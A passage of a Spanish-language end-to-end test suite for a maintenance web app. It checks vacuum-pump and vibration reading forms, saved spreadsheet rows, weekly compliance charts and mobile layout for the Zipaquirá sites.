      await guardarLecturaFormato('z1vac'); out.sullair.guardado = msg();
      elegir('BOMBA DE VACIO PNEUMOFORE 2');
      out.pneumofore2 = { etiquetas: etiquetas(), formato: document.getElementById('z1vac_formato').textContent, avance: document.querySelector('#z1vac_campos .avance-texto')?.textContent };
      tecnico();
      poner({ PresionAbsolutaVacio: '185', Feedback: '186', Setpoint: '190', LocalFeedback: '187', EstadoVariador: 'En marcha' });
      await guardarLecturaFormato('z1vac'); out.pneumofore2.guardado = msg();
      elegir('BOMBA DE VACIO PNEUMOFORE 10');
      out.pneumofore = { etiquetas: etiquetas(), formato: document.getElementById('z1vac_formato').textContent,
        signo: !!document.querySelector('#z1vac_campos .btn-signo') };
      tecnico();
      poner({ PresionAbsolutaVacio: '180', DiferencialFiltroAdmision: '0.05', TempAceite: '72', ParMotor: '61', Setpoint: '190', Feedback: '181', Frecuencia: '48.2',
        VelocidadMotor: '1446', Intensidad: '92', TempVariador: '41', DriveStatus: 'Run', Potencia: '47', HorasServicio: '30120' });
      await guardarLecturaFormato('z1vac'); out.pneumofore.guardado = msg();
      out.cumplimiento = !!document.getElementById('z1vac_cumpResumen');
      const ap = VARIABLES_APARTADOS.find(a => a.key === 'z1vac');
      out.variables = ap ? { sedes: ap.sedes.join(), sullair: ap.fuentes[0].campos('BOMBA DE VACIO SULLAIR 1').length,
        pneumofore: ap.fuentes[0].campos('BOMBA DE VACIO PNEUMOFORE 3').length, enLaSede: _apartadosVariablesDe('zipaquira').some(a => a.key === 'z1vac') } : null;
      // Lo que ya no se toma: no se pide, pero las lecturas que lo tienen lo siguen mostrando.
      const lecturas = _lecturasFormato.z1vac, vieja = lecturas.find(x => x.Fecha === '2026-12-20'), p1 = _pestanaFormato('z1vac');
      const enGrafica = l => ap.fuentes[0].campos('BOMBA DE VACIO SULLAIR 1', l).map(c => c.col).includes('BvacTempAgua');
      out.antes = { doc: _htmlDocumentoLecturaFormato(p1, vieja, true).replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' '), grafica: [enGrafica([vieja]), enGrafica(lecturas.filter(x => x !== vieja))],
        editor: _cfgFormatosParaEditar('zipaquira', p1).map(f => f.datos.campos.filter(c => !c.archivado).length + '/' + f.datos.campos.length).join() };
      out.docNuevo = _htmlDocumentoLecturaFormato(p1, lecturas.find(x => x.Equipo === 'BOMBA DE VACIO PNEUMOFORE 10'), true).replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ');
      const z2 = PESTANAS_FORMATOS_POR_SEDE.zipaquira2.find(x => x.key === 'z2vac');
      out.z2Variables = ['SULLAIR 1', 'PNEUMOFORE 1', 'PNEUMOFORE 10', 'IR 6'].map(e => _camposFormulario(_formatoDeLectura(z2, 'BOMBA DE VACIO ' + e, '', 'zipaquira2')).length).join();
      // Los horómetros de los demás reportes de Zipaquirá se enlazan con el Plan como antes.
      out.horas = { mapeado: _equipoDeHorasDelReporte('Compresor de Alta Presión #1'), sinMapa: _equipoDeHorasDelReporte('CA1') };
      // Zipaquirá 2 sigue con sus 14 bombas; Zipaquirá 2 no ve la pestaña de Zipaquirá.
      out.z2 = { bombas: _gruposEquiposPestana(PESTANAS_FORMATOS_POR_SEDE.zipaquira2.find(x => x.key === 'z2vac'), 'zipaquira2').flatMap(g => g.equipos).length,
        pestanas: _pestanasFormatosDe('zipaquira2').map(x => x.key).join() };
      return out;
    });
    const vac = fake.hoja(id1, 'LecturasBombasVacio') || [[]];
    const col = c => vac[0].indexOf(c);
    const fila = e => vac.find(f => f[col('Equipo')] === e) || [];
    const sul = fila('BOMBA DE VACIO SULLAIR 2'), pne = fila('BOMBA DE VACIO PNEUMOFORE 10');
    const val = (f, cs) => cs.map(c => f[col('Bvac' + c)]).join();
    const pne2 = fila('BOMBA DE VACIO PNEUMOFORE 2'), bomba = 'Presión absoluta de vacío [mbar],Diferencial del filtro de admisión [bar],Temperatura de aceite [°C],';
    check('Bombas de vacío en Zipaquirá: las 4 Pneumofore y las 3 Sullair, cada una con las variables de su documento y en su orden; los técnicos son los de los demás reportes de Zipaquirá',
      r.pestana === 'Bombas de Vacío' && r.grupos === 'Pneumofore:4 | Sullair:3' && r.tecnicos.length > 1 && r.tecnicosIguales
      && r.pneumofore2.etiquetas === bomba + 'Feedback [mbar],Setpoint [mbar],Local Feedback [mbar],Frecuencia [Hz],Par del motor [%],Intensidad [A],Estado,Temperatura [°C],Potencia [kW],Horas de servicio'
      && /Bomba de vacío Pneumofore \(13 variables\)/.test(r.pneumofore2.formato) && r.pneumofore2.avance === '0 de 13 variables'
      && r.pneumofore.etiquetas === bomba + 'Par del motor [%],Setpoint [mbar],Feedback [mbar],Frecuencia [Hz],Velocidad del motor [rpm],Intensidad [A],Temperatura [°C],DriveStatus,Potencia [kW],Horas de servicio'
      && /Bomba de vacío Pneumofore 10 \(13 variables\)/.test(r.pneumofore.formato) && !r.pneumofore.signo
      && r.sullair.etiquetas === 'Inlet Filter [inHg],Inlet Vacuum [inHg],Oil Pressure [PSI],Discharge Temp [°C],Fluid Filter [PSI],Separator [PSI],Horas de servicio'
      && /Bomba de vacío Sullair \(7 variables\)/.test(r.sullair.formato) && r.sullair.signo === 'FiltroVacio,VacioEntrada',
      { pestana: r.pestana, grupos: r.grupos, tecnicos: r.tecnicos.length, tecnicosIguales: r.tecnicosIguales, sullair: r.sullair, pneumofore2: r.pneumofore2, pneumofore: r.pneumofore });
    check('Bombas de vacío en Zipaquirá: se guardan en su hoja (las columnas nuevas, al final; las de antes, en su sitio); salen en Variables y en el cumplimiento',
      /^Lectura LBV-0002(-\w+)? de BOMBA DE VACIO SULLAIR 2 guardada\.$/.test(r.sullair.guardado)
      && /^Lectura LBV-0003(-\w+)? de BOMBA DE VACIO PNEUMOFORE 2 guardada\. Quedaron 8 variables vacías\.$/.test(r.pneumofore2.guardado)
      && /^Lectura LBV-0004(-\w+)? de BOMBA DE VACIO PNEUMOFORE 10 guardada\.$/.test(r.pneumofore.guardado)
      && vac[0].slice(0, colsAntes.length).join() === colsAntes.join() && vac[1].slice(0, colsAntes.length).join() === filaAntes.join()
      && val(sul, ['FiltroVacio', 'VacioEntrada', 'PresionAceite', 'TempDescarga', 'FiltroFluido', 'Separador', 'HorasServicio', 'TempAgua']) === '2,24,21,88,5,4,15230.5,'
      && val(pne2, ['PresionAbsolutaVacio', 'Feedback', 'Setpoint', 'LocalFeedback', 'EstadoVariador']) === '185,186,190,187,En marcha' && pne2[col('Estado')] === 'Activo'
      && val(pne, ['PresionAbsolutaVacio', 'DiferencialFiltroAdmision', 'TempAceite', 'ParMotor', 'Setpoint', 'Feedback', 'Frecuencia', 'VelocidadMotor', 'Intensidad', 'TempVariador', 'DriveStatus', 'Potencia', 'HorasServicio'])
        === '180,0.05,72,61,190,181,48.2,1446,92,41,Run,47,30120'
      && /DriveStatus:? Run/.test(r.docNuevo) && /Velocidad del motor \[rpm\]:? 1446/.test(r.docNuevo)
      && fake.hoja(id2, 'LecturasBombasVacio').length === 0 && r.cumplimiento
      && r.variables && r.variables.sedes === 'zipaquira' && r.variables.sullair === 7 && r.variables.pneumofore === 12 && r.variables.enLaSede,
      { sullair: r.sullair.guardado, pneumofore2: r.pneumofore2.guardado, pneumofore: r.pneumofore.guardado, sul, pne2, pne, cols: vac[0], doc: r.docNuevo, variables: r.variables, cumplimiento: r.cumplimiento });
    check('Bombas de vacío en Zipaquirá: la temperatura de agua ya no se pide, pero las lecturas de antes la conservan (documento y gráfica) y en Configuración queda archivada; Zipaquirá 2 sigue con sus 3 variables',
      /Temperatura de agua \[°C\]:? 28/.test(r.antes.doc) && /Oil Pressure \[PSI\]:? 20/.test(r.antes.doc) && r.antes.grafica.join() === 'true,false' && r.antes.editor === '13/13,13/13,7/8'
      && r.z2Variables === '3,3,3,3', { antes: r.antes, z2: r.z2Variables });
    check('Bombas de vacío en Zipaquirá: los horómetros de sus otros reportes se enlazan con el Plan como antes; Zipaquirá 2 sigue igual (14 bombas, sin la pestaña de Zipaquirá)',
      r.horas.mapeado === 'CA1' && r.horas.sinMapa === '' && r.z2.bombas === 14 && r.z2.pestanas === 'z2sec,z2vac', { horas: r.horas, z2: r.z2 });
    // Una hoja nueva con más de 26 columnas nace con las que lleva; si hay que
    // ampliar una que ya existe y el proxy no deja (un operario), se dice.
    const nueva = await p.evaluate(async () => { const cols = Array.from({ length: 60 }, (_, i) => 'C' + i); await asegurarHoja('HojaAncha', cols); return cols.length; });
    const operario = sheetsEnMemoria({ anchoFijo: true, amplia: false });
    operario.crear(id1, 'LecturasBombasVacio', [colsAntes, filaAntes]);
    await p.unroute('**/sheets/v4/**').catch(() => {}); await p.route('**/sheets/v4/**', operario.route);
    const sinPermiso = await p.evaluate(async () => { delete _cacheEncabezadosHoja.LecturasBombasVacio; _hojasExistentesCache = null; await inicializarLecturaFormato('z1vac'); return document.getElementById('z1vac_tablaWrap').textContent; });
    check('Hojas anchas: la que ya existe se amplía para las variables nuevas, una nueva nace con su ancho y, sin permiso para ampliarla, se dice qué hacer',
      vac[0].length === 32 && fake.ancho(id1, 'LecturasBombasVacio') === 32 && nueva === 60 && fake.ancho(id1, 'HojaAncha') === 60 && fake.hoja(id1, 'HojaAncha')[0].length === 60
      && /LecturasBombasVacio necesita más columnas\. Pídele a un administrador/.test(sinPermiso) && operario.hoja(id1, 'LecturasBombasVacio')[0].length === 16,
      { cols: vac[0].length, ancho: fake.ancho(id1, 'LecturasBombasVacio'), nueva: fake.ancho(id1, 'HojaAncha'), sinPermiso });
    check('Bombas de vacío en Zipaquirá: sin errores de JS ni avisos', errs.length === 0 && r.avisos.length === 0, { errs: errs.slice(0, 2), avisos: r.avisos });
    await ctx.close();
  }
  {
    // Zipaquirá: medición de vibraciones de las bombas de vacío de Falcon. Un
    // solo reporte con las ocho bombas; en la hoja, una fila por bomba.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id1 = await p.evaluate(() => OPERACIONES.zipaquira.spreadsheetId);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const avisos = []; window.alert = m => avisos.push(String(m));
      const preguntas = []; let responder = true;
      window.confirmarAccion = async o => { preguntas.push(o.titulo + ' ' + o.texto); return responder; };
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      await showPanel('cronograma'); await espera(600);
      const out = { avisos, preguntas, pestana: document.getElementById('cronTab-z1vib')?.textContent.trim() || '' };
      cronMostrarSubTab('z1vib'); await espera(600);
      const $ = id => document.getElementById(id), msg = () => $('z1vib_msg').textContent;
      const poner = (id, v) => { const el = $('z1vib_' + id); el.value = v; el.dispatchEvent(new Event(el.tagName === 'SELECT' ? 'change' : 'input', { bubbles: true })); };
      const visibles = i => [...document.querySelectorAll(`#z1vib_${i}_bomba .vib-medida`)].filter(x => x.offsetParent).length;
      out.bombas = [...document.querySelectorAll('#z1vib_campos .vib-nombre')].map(x => x.childNodes[0].textContent + '|' + x.querySelector('small').textContent);
      out.sinElegir = visibles(0);
      poner('0_VibEstado', 'ON'); poner('1_VibEstado', 'OFF');
      out.on = visibles(0); out.off = visibles(1);
      out.puntos = [...document.querySelectorAll('#z1vib_0_bomba .titulo-grupo')].map(x => x.textContent).join();
      out.medidas = [...document.querySelectorAll('#z1vib_0_g0 + .vib-medidas label')].map(x => x.textContent.trim()).join();
      out.sinSigno = !document.querySelector('#z1vib_campos .btn-signo');
      // Lo que falta: el técnico, el ON/OFF de cada bomba, un número mal escrito y las mediciones sin llenar.
      await guardarLecturaFormato('z1vib'); out.sinTecnico = msg();
      const sel = $('z1vib_tecnico');
      out.tecnicosIguales = JSON.stringify([...sel.options].map(o => o.value).filter(Boolean)) === JSON.stringify(_tecnicosConAjustes('zipaquira', TECNICOS_REPORTE_COMPRESORES).concat('Otras'));
      sel.value = sel.options[1].value;
      await guardarLecturaFormato('z1vib'); out.sinEstado = msg(); out.enfoca = document.activeElement.id;
      for (let i = 2; i < 8; i++) poner(i + '_VibEstado', i === 5 ? 'OFF' : 'ON');
      const medir = (i, hasta = 4) => { for (let n = 1; n <= hasta; n++) { poner(`${i}_VibP${n}Aceleracion`, String(i + 1) + '.' + n); poner(`${i}_VibP${n}Velocidad`, '0.' + n + i); poner(`${i}_VibP${n}Desplazamiento`, '0.0' + n + i); } };
      [0, 2, 3, 4, 6].forEach(i => medir(i)); medir(7, 2);
      poner('3_VibP2Velocidad', '1..5');
      await guardarLecturaFormato('z1vib'); out.malEscrito = msg(); out.enfoca2 = document.activeElement.id;
      poner('3_VibP2Velocidad', '0.23');
      out.avance = document.querySelector('#z1vib_campos .avance-texto')?.textContent || '';
      responder = false; await guardarLecturaFormato('z1vib'); out.sigueLleno = $('z1vib_0_VibP1Aceleracion').value;
      responder = true; await guardarLecturaFormato('z1vib'); out.guardado = msg();
      out.limpio = !$('z1vib_0_VibEstado').value && !$('z1vib_0_VibP1Aceleracion').value;
      // La tabla: un renglón por reporte, no por bomba.
      const codigo = _lecturasFormato.z1vib[0].Codigo;
      $('z1vib_filtroDesde').value = '2020-01-01'; renderTablaLecturasFormato('z1vib'); await espera(500);
      out.tabla = [...document.querySelectorAll('#z1vib_tablaWrap tbody tr')].map(t => t.textContent.replace(/\s+/g, ' ').trim());
      verLecturaFormato('z1vib', codigo);
      const doc = document.querySelector('.ventana-fondo');
      out.documento = doc.textContent.replace(/\s+/g, ' '); out.tablasDoc = doc.querySelectorAll('table').length; doc.remove();
      const ap = _apartadosVariablesDe('zipaquira').find(a => a.key === 'z1vib');
      out.variables = ap ? { equipos: ap.lista().length, campos: ap.fuentes[0].campos('BOMBA DE VACIO KAESER 7').map(c => c.label) } : null;
      out.otrasSedes = ['zipaquira2', 'peru'].every(s => !_pestanasFormatosDe(s).some(x => x.key === 'z1vib'));
      // Las bombas que ya tienen lecturas llevan el mismo nombre que en "Bombas de Vacío" (la 4 del documento es la Pneumofore 10). La Kaeser 7 no está en esa pestaña, pero sí en el inventario.
      const deVacio = _apartadosVariablesDe('zipaquira').find(a => a.key === 'z1vac').lista();
      out.sinPareja = _vibEquipos(_pestanaFormato('z1vib')).filter(e => !deVacio.includes(e)).join();
      out.enInventario = _vibEquipos(_pestanaFormato('z1vib')).every(e => EQUIPOS_ZIPAQUIRA2['Bombas de Vacío'].includes(e));
      return out;
    });
    // En un celular angosto (360 px) y en el computador nada se sale: ni las mediciones ni la tabla del documento.
    const seCorta = async (width, ancha) => { await p.setViewportSize({ width, height: 740 }); return p.evaluate(async ancha => {
      // Una letra más ancha que la de este equipo: cada celular trae la suya.
      const letra = document.createElement('style');
      if (ancha) letra.textContent = "* { font-family: 'DejaVu Sans', Verdana, sans-serif !important; letter-spacing: .04em !important }";
      document.head.append(letra);
      const el = document.getElementById('z1vib_0_VibEstado'); el.value = 'ON'; el.dispatchEvent(new Event('change', { bubbles: true }));
      verLecturaFormato('z1vib', _lecturasFormato.z1vib[0].Codigo); await new Promise(x => setTimeout(x, 200));
      const seSale = x => x.scrollWidth > x.clientWidth + 1;
      const doc = document.querySelector('.ventana-fondo');
      const res = { etiquetas: [...document.querySelectorAll('#z1vib_0_bomba .vib-medida label')].filter(seSale).length,
        tablas: [...doc.querySelectorAll('table')].filter(t => seSale(t.parentElement)).length, pagina: seSale(document.documentElement) };
      doc.remove(); letra.remove(); el.value = ''; el.dispatchEvent(new Event('change', { bubbles: true }));
      return res;
    }, ancha); };
    const cortes = { celular: await seCorta(360), letraAncha: await seCorta(360, true), computador: await seCorta(1366) };
    // El cumplimiento va por semana (se mide los sábados): cuenta el reporte de
    // cualquier día de la semana y no cobra lo anterior al reporte ni el sábado de hoy.
    const cumplimiento = async (hoy, desde, hasta, fechas) => {
      await p.clock.setFixedTime(new Date(hoy + 'T09:00:00'));
      return p.evaluate(async ([desde, hasta, fechas]) => {
        const v = _pestanaFormato('z1vib');
        const filas = fechas.flatMap(Fecha => _vibEquipos(v).map(Equipo => ({ Fecha, Equipo, Tecnico: 'Ana Prueba', Estado: 'Activo' })));
        await _cargarGraficas();
        _renderCumplimientoReporteTecnico(filas, null, 'z1vib_cumpResumen', 'chartCumplimiento_z1vib', '_chartCumplimiento_z1vib', desde, hasta, 'Equipo', v.semanal);
        const g = window._chartCumplimiento_z1vib, texto = document.getElementById('z1vib_cumpResumen').textContent;
        return { texto, visible: !document.getElementById('chartCumplimiento_z1vib').parentElement.hidden,
          puntos: g ? g.data.labels.map((l, i) => l + '=' + g.data.datasets[0].data[i]).join() : '',
          quien: g ? [].concat(g.options.plugins.tooltip.callbacks.label({ dataIndex: 0, raw: 100 })).join(' ') : '' };
      }, [desde, hasta, fechas]);
    };
    const cump = {
      titulo: await p.evaluate(() => document.querySelector('[data-cumplimiento-formato="z1vib"]')?.textContent.replace(/\s+/g, ' ').trim() || ''),
      // Medido el martes 29 y el lunes 11; la semana del 4 nadie midió.
      semanas: await cumplimiento('2027-01-13', '2026-12-30', '2027-01-13', ['2026-12-29', '2027-01-11']),
      sabadoATiempo: await cumplimiento('2027-01-16', '2027-01-05', '2027-01-16', ['2027-01-04']),
      domingoSinMedir: await cumplimiento('2027-01-17', '2027-01-06', '2027-01-17', ['2027-01-04']),
      antesDeEmpezar: await cumplimiento('2026-12-23', '2026-12-17', '2026-12-23', []),
    };
    const filas = () => { const [cab, ...f] = fake.hoja(id1, 'LecturasVibraciones') || [[]]; return f.map(x => Object.fromEntries(cab.map((c, i) => [c, x[i] ?? '']))); };
    const antes = filas();
    await p.evaluate(async () => { await eliminarLecturaFormato('z1vib', _lecturasFormato.z1vib[0].Codigo); });
    const despues = filas();
    // De verdad, desde la hoja: el rango es un miércoles y el reporte, del martes de esa semana.
    await p.clock.setFixedTime(new Date('2026-12-30T09:00:00'));
    cump.leido = await p.evaluate(async () => {
      const v = _pestanaFormato('z1vib'), cols = await asegurarHoja(v.hoja, _colsHojaLecturas(v));
      await appendHoja(v.hoja, _vibEquipos(v).map(Equipo => cols.map(c => ({ Codigo: 'VIB-0099', Fecha: '2026-12-29', Equipo, Tecnico: 'Ana Prueba', Estado: 'Activo' })[c] ?? '')));
      document.getElementById('cronDashDesde').value = document.getElementById('cronDashHasta').value = '2026-12-30';
      _renderCumplimientoLecturasFormato('2026-12-30', '2026-12-30');
      await new Promise(x => setTimeout(x, 700));
      return document.getElementById('z1vib_cumpResumen').textContent;
    });
    const de = e => antes.find(f => f.Equipo === 'BOMBA DE VACIO ' + e) || {};
    check('Vibraciones en Zipaquirá: pestaña con las ocho bombas del documento en su orden; al poner ON salen los 4 puntos con aceleración, velocidad y desplazamiento, y en OFF no se pide nada',
      r.pestana === 'Vibraciones Bombas de Vacío' && r.bombas.join() === ['PNEUMOFORE 1|UV30 V55', 'PNEUMOFORE 2|UV30 V55', 'PNEUMOFORE 3|UV30 V55', 'SULLAIR 1|SV 20', 'SULLAIR 2|SV 20', 'SULLAIR 3|SV 20', 'PNEUMOFORE 10|UV30 V55', 'KAESER 7|CSV 150'].map(x => 'BOMBA DE VACIO ' + x).join()
      && r.sinElegir === 0 && r.on === 12 && r.off === 0 && r.puntos === 'Punto 1,Punto 2,Punto 3,Punto 4'
      && r.medidas === 'Aceleración A · m/s²,Velocidad V · cm/s,Desplazamiento D · mm' && r.sinSigno && r.tecnicosIguales,
      { pestana: r.pestana, bombas: r.bombas, sinElegir: r.sinElegir, on: r.on, off: r.off, puntos: r.puntos, medidas: r.medidas, tecnicosIguales: r.tecnicosIguales });
    check('Vibraciones: avisa lo que falta y vuelve a ese campo (técnico, ON/OFF, un número mal escrito); con mediciones sin llenar pregunta antes de guardar',
      /^Elige el técnico/.test(r.sinTecnico) && /^Di si están en ON o en OFF: PNEUMOFORE 3, SULLAIR 1, .*KAESER 7\.$/.test(r.sinEstado) && r.enfoca === 'z1vib_2_VibEstado'
      && /^SULLAIR 1: El campo "Punto 2 — Velocidad V \[cm\/s\]" debe tener un número/.test(r.malEscrito) && r.enfoca2 === 'z1vib_3_VibP2Velocidad'
      && r.avance === '74 de 80 variables' && r.preguntas.length === 2 && /Faltan datos en: KAESER 7 \(Punto 3 y Punto 4\)\./.test(r.preguntas[0]) && r.sigueLleno === '1.1',
      { sinTecnico: r.sinTecnico, sinEstado: r.sinEstado, enfoca: r.enfoca, malEscrito: r.malEscrito, enfoca2: r.enfoca2, avance: r.avance, preguntas: r.preguntas, sigueLleno: r.sigueLleno });
    check('Vibraciones: se guarda una fila por bomba con el mismo código, y la tabla y el documento lo muestran como un solo reporte',
      /^Reporte VIB-0001(-\w+)? guardado: 6 bombas en ON y 2 en OFF\. Quedó sin llenar: KAESER 7/.test(r.guardado) && r.limpio
      && antes.length === 8 && new Set(antes.map(f => f.Codigo)).size === 1 && antes.every(f => f.Estado === 'Activo' && f.Tecnico && f.Fecha)
      && de('PNEUMOFORE 1').VibEstado === 'ON' && de('PNEUMOFORE 1').VibP4Desplazamiento === '0.040' && de('SULLAIR 1').VibP2Velocidad === '0.23'
      && de('PNEUMOFORE 2').VibEstado === 'OFF' && de('PNEUMOFORE 2').VibP1Aceleracion === '' && de('KAESER 7').VibP2Aceleracion === '8.2' && de('KAESER 7').VibP3Aceleracion === ''
      && r.tabla.length === 1 && /6 bombas en ON y 2 en OFF/.test(r.tabla[0]) && r.tablasDoc === 6
      && /BOMBA DE VACIO PNEUMOFORE 2 · UV30 V55 — OFF En OFF: sin medición\./.test(r.documento) && /Punto 1 ?1\.1 ?0\.10 ?0\.010/.test(r.documento),
      { guardado: r.guardado, limpio: r.limpio, filas: antes.length, primera: antes[0], tabla: r.tabla, tablasDoc: r.tablasDoc, documento: r.documento.slice(0, 700) });
    check('Vibraciones: cada bomba se grafica en Variables (12 mediciones); no sale en las otras sedes; Eliminar quita las ocho filas del reporte',
      r.variables && r.variables.equipos === 8 && r.variables.campos.length === 12 && r.variables.campos[0] === 'Punto 1 — Aceleración A [m/s²]'
      && r.sinPareja === 'BOMBA DE VACIO KAESER 7' && r.enInventario && r.otrasSedes && despues.length === 8 && despues.every(f => f.Estado === 'Eliminada'),
      { variables: r.variables, sinPareja: r.sinPareja, enInventario: r.enInventario, otrasSedes: r.otrasSedes, estados: despues.map(f => f.Estado).join() });
    check('Vibraciones: su cumplimiento va en el Dashboard por semana (los sábados): cuenta el reporte de cualquier día de la semana, marca la semana sin medir, y no cobra el sábado de hoy ni lo anterior al reporte',
      /^Cumplimiento semanal — Vibraciones Bombas de Vacío/.test(cump.titulo) && /Se mide los sábados/.test(cump.titulo)
      && cump.semanas.puntos === '02/01=100,09/01=0,16/01=100' && /^Cumplimiento: 67% \(16 de 24 reportes · 8 equipos × 3 semanas\)$/.test(cump.semanas.texto) && /Lo hizo:\s+• Ana Prueba \(29\/12\)/.test(cump.semanas.quien)
      && cump.sabadoATiempo.puntos === '09/01=100' && cump.domingoSinMedir.puntos === '09/01=100,16/01=0'
      && !cump.antesDeEmpezar.visible && cump.antesDeEmpezar.texto === 'Todavía no hay mediciones. La primera toca el sábado 02/01/2027.' && cump.semanas.visible
      && /^Cumplimiento: 100% \(8 de 8 reportes · 8 equipos × 1 semana\)$/.test(cump.leido), cump);
    check('Vibraciones: en un celular de 360 px (también con una letra ancha) y en el computador no se corta ninguna etiqueta del formulario ni la tabla del documento',
      Object.values(cortes).every(c => c.etiquetas === 0 && c.tablas === 0 && !c.pagina), cortes);
    check('Vibraciones: sin errores de JS ni avisos', errs.length === 0 && r.avisos.length === 0, { errs: errs.slice(0, 2), avisos: r.avisos });
    await ctx.close();
  }
  {
    // Zipaquirá: vibraciones de los demás motores de Falcon (drycoolers,
    // compresores de tornillo y recirculación), también en un solo reporte.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id1 = await p.evaluate(() => OPERACIONES.zipaquira.spreadsheetId);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const avisos = []; window.alert = m => avisos.push(String(m));
      const preguntas = []; window.confirmarAccion = async o => { preguntas.push(o.titulo + ' ' + o.texto); return true; };
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      await showPanel('cronograma'); await espera(600);
      const out = { avisos, preguntas, pestana: document.getElementById('cronTab-z1vdr')?.textContent.trim() || '' };
      cronMostrarSubTab('z1vdr'); await espera(600);
      const $ = id => document.getElementById(id), msg = () => $('z1vdr_msg').textContent;
      const poner = (id, v) => { const el = $('z1vdr_' + id); el.value = v; el.dispatchEvent(new Event(el.tagName === 'SELECT' ? 'change' : 'input', { bubbles: true })); };
      const puntos = i => [...document.querySelectorAll(`#z1vdr_${i}_bomba .titulo-grupo`)].filter(x => x.offsetParent).map(x => x.textContent).join();
      // Las secciones y los equipos, en el orden del documento.
      out.orden = [...document.querySelectorAll('#z1vdr_campos .vib-seccion, #z1vdr_campos .vib-nombre')].map(x => x.textContent).join('|');
      out.tecnicos = JSON.stringify([...$('z1vdr_tecnico').options].map(o => o.value)) === JSON.stringify([...$('z1vib_tecnico').options].map(o => o.value).slice(0, 1).concat(_tecnicosConAjustes('zipaquira', TECNICOS_REPORTE_COMPRESORES), 'Otras'));
      out.estados = document.querySelectorAll('#z1vdr_campos .vib-estado select').length;
      $('z1vdr_tecnico').value = $('z1vdr_tecnico').options[1].value;
      for (let i = 0; i < 14; i++) if (i !== 9) poner(i + '_VibEstado', [0, 8, 12].includes(i) ? 'ON' : 'OFF');
      await guardarLecturaFormato('z1vdr'); out.sinEstado = msg();
      poner('9_VibEstado', 'OFF');
      out.bomba = puntos(0); out.compresor = puntos(8); out.apagado = puntos(9);
      const medir = (id, base) => { for (let n = 1; n <= 4; n++) { poner(`${id}P${n}Aceleracion`, base + '.' + n); poner(`${id}P${n}Velocidad`, '0.' + n); poner(`${id}P${n}Desplazamiento`, '0.0' + n); } };
      medir('0_Vib', 1); medir('8_VibMotor', 2); medir('12_Vib', 4);
      poner('8_VibVentiladorP1Aceleracion', '3.1'); poner('8_VibVentiladorP1Velocidad', '0.5'); poner('8_VibVentiladorP1Desplazamiento', '0.05');
      await guardarLecturaFormato('z1vdr'); out.guardado = msg();
      const codigo = _lecturasFormato.z1vdr[0].Codigo;
      $('z1vdr_filtroDesde').value = '2020-01-01'; renderTablaLecturasFormato('z1vdr'); await espera(500);
      out.tabla = [...document.querySelectorAll('#z1vdr_tablaWrap tr')].map(t => t.textContent.replace(/\s+/g, ' ').trim());
      verLecturaFormato('z1vdr', codigo);
      const doc = document.querySelector('.ventana-fondo');
      out.documento = doc.textContent.replace(/\s+/g, ' ');
      // En el PDF, cada fila (dos equipos) es un bloque que no se parte entre dos hojas.
      out.filasPdf = [...doc.querySelectorAll('[style*="page-break-inside"]')].map(x => x.children.length).join();
      out.filasCompresor = [...doc.querySelectorAll('table')][1]?.innerText.split('\n').map(x => x.split('\t')[0]).filter(x => /^(Motor|Ventilador|Punto \d)/.test(x)).join();
      doc.remove();
      const ap = _apartadosVariablesDe('zipaquira').find(a => a.key === 'z1vdr');
      out.variables = ap ? { equipos: ap.lista().length, bomba: ap.fuentes[0].campos('DRYCOOLER 1 BOMBA 1').length, compresor: ap.fuentes[0].campos('COMPRESOR NX220').map(c => c.label) } : null;
      out.otrasSedes = ['zipaquira2', 'peru'].every(s => !_pestanasFormatosDe(s).some(x => x.key === 'z1vdr'));
      out.cumplimiento = document.querySelector('[data-cumplimiento-formato="z1vdr"]')?.textContent.replace(/\s+/g, ' ').trim() || '';
      return out;
    });
    const cortes = {};
    for (const width of [360, 1366]) {
      await p.setViewportSize({ width, height: 740 });
      cortes[width] = await p.evaluate(async () => {
        const el = document.getElementById('z1vdr_8_VibEstado'); el.value = 'ON'; el.dispatchEvent(new Event('change', { bubbles: true }));
        verLecturaFormato('z1vdr', _lecturasFormato.z1vdr[0].Codigo); await new Promise(x => setTimeout(x, 200));
        const seSale = x => x.scrollWidth > x.clientWidth + 1, doc = document.querySelector('.ventana-fondo');
        const res = [...document.querySelectorAll('#z1vdr_8_bomba .vib-medida label')].filter(seSale).length
          + [...doc.querySelectorAll('table')].filter(t => seSale(t.parentElement)).length + (seSale(document.documentElement) ? 1 : 0);
        doc.remove(); return res;
      });
    }
    const [cab, ...filas] = fake.hoja(id1, 'LecturasVibracionesDrycoolers') || [[]];
    const datos = filas.map(f => Object.fromEntries(cab.map((c, i) => [c, f[i] ?? ''])));
    const de = e => datos.find(f => f.Equipo === e) || {};
    check('Vibraciones Drycoolers: pestaña aparte con los 14 equipos del documento por sección; un ON/OFF por bomba y uno por compresor, que en ON pide el motor y el ventilador',
      r.pestana === 'Vibraciones Drycoolers' && r.tecnicos && r.estados === 14
      && r.orden === 'Drycoolers|' + [1, 2, 3, 4].flatMap(d => [1, 2].map(x => `DRYCOOLER ${d} BOMBA ${x}`)).join('|')
        + '|Compresores de tornillo|COMPRESOR NX220|COMPRESOR IR160|COMPRESOR NX55|COMPRESOR NX18|Bombas de recirculación (segundo piso)|BOMBA DE RECIRCULACION 1|BOMBA DE RECIRCULACION 2'
      && /^Di si está en ON o en OFF: COMPRESOR IR160\.$/.test(r.sinEstado) && r.bomba === 'Punto 1,Punto 2,Punto 3,Punto 4' && r.apagado === ''
      && r.compresor === ['Motor', 'Ventilador'].flatMap(x => [1, 2, 3, 4].map(n => `${x} — Punto ${n}`)).join(), r);
